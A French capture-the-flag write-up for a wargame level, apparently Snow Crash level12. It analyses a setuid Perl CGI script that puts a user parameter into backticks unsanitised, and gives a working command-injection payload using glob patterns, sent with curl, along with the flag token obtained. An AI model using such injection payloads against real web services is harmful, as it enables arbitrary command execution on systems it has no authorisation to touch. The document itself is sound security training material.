# Fichier & Permissions

```bash
$> pwd
/home/user/level12

$> ls -la
-rwsr-sr-x+ 1 flag12  level12  464 Mar  5  2016 level12.pl*
```

Le home contient un seul fichier d'interet: level12.pl
--> Fichier en perl
--> Possede les droits suid de flag12


# Analyse de l'executable

```bash
$> cat level12.pl
#!/usr/bin/env perl
# localhost:4646
use CGI qw{param};
print "Content-type: text/html\n\n";

sub t {
  $nn = $_[1];
  $xx = $_[0];
  $xx =~ tr/a-z/A-Z/; 
  $xx =~ s/\s.*//;
  @output = `egrep "^$xx" /tmp/xd 2>&1`;
  foreach $line (@output) {
      ($f, $s) = split(/:/, $line);
      if($s =~ $nn) {
          return 1;
      }
  }
  return 0;
}

sub n {
  if($_[0] == 1) {
      print("..");
  } else {
      print(".");
  }    
}

n(t(param("x"), param("y")));

$> ./level12.pl 
Content-type: text/html

..
```

Les seules lignes qui nous interesse sont les premieres de la subroutine t().
On peut faire une injection grace aux backtics contenant la variable $xx, qui contient une string modifiee via patterns regex de celle qu'on envoie en argument lorsqu'on appelle le programme.

Donc on a juste a comprendre ces lignes;
1. $xx = $_[0];
    On stock la valeur envoyee dans le parametre x dans $xx.

2. $xx =~ tr/a-z/A-Z/; 
    =~ est l'operateur de liaison et va appliquer la regex qui le suit a la variable $xx
    (On peut aussi l'utiliser pour tester si un pattern contient une string. L'expression "abdc" ~= /bdc retourne true).
    tr indique une traduction.
    Ici on va donc remplacer les minuscules par des MAJUSCULES.

3. $xx =~ s/\s.*//;
    s indique une substitution.
    Ici on va donc substituer \s.*
    --> \s matche n'importe quel whitespace
    --> .* equivaut a n'importe quel char (sauf newline) pouvant etre presents ou non
    --> // est un pattern vide
    ==> On va donc supprimer tout ce qui suit le premier whitespace de la premiere ligne

4. @output = `egrep "^$xx" /tmp/xd 2>&1`;
    On stock dans un array les resultats de egrep.
    egrep renvoie toutes les lignes de /tmp/xd qui commencent par le pattern $xx.
    On redirige les erreurs vers stdout.


# Reseau

```bash
$> netstat -tuln
tcp6       0      0 :::4646                 :::*                    LISTEN
```

On voit bien un service sur le port 4646.


# Solution

On utilise la commande suivante:
```bash
$> curl 'http://localhost:4646/?x=payload'
```

Tout d'abord on veut creer un script qui execute ce que l'on veut, a savoir:
```bash
getflag > /tmp/flag
chmod 777 /tmp/flag
```
L'important est de nommer le fichier sans minuscule, donc en MAJUSCULE ou _.
On le place dans /tmp et on le chmod pour que tout le monde puisse l'executer.

Cela fait, on peut utiliser plusieurs version de payload, chacun faisant la meme chose:

x=`/???/SCRIPT` ou x=%24%28/???/SCRIPT%29 (on utilise encodage URL pour avoir $(/???/SCRIPT)).

Arrive a la ligne:
@output = `egrep "^$xx" /tmp/xd 2>&1`;

La ligne devient 
```bash
`egrep "`/???/_`" /tmp/xd 2>&1`;
```
/???/SCRIPT sera interprete comme etant /tmp/SCRIPT et s'executera (avant la commande egrep) car il est entre backticks, placant le retour de getflag dans /tmp/flag.
La commande egrep echoue mais on trouve quand meme notre fichier.

```bash
$> cat _ 
getflag > /tmp/flag
chmod 777 /tmp/flag
$> cp _ /tmp/_
$> curl 'http://localhost:4646/?x=`/???/_`'
$> cat /tmp/flag
Check flag.Here is your token : g1qKMiRpXf53AWhDaU7FEkczr
```

Attention a bien utiliser des guillemets simples et pas doubles lors du curl. C'est primordial pour eviter que notre commande ne s'execute avant curl.

# Websites:

https://perldoc.perl.org/perlre
https://www.w3schools.com/tags/ref_urlencode.asp
https://jrb.nz/posts/bash-tricks/
https://insert-script.blogspot.com/2013/11/non-alpha-numeric-shellscript.html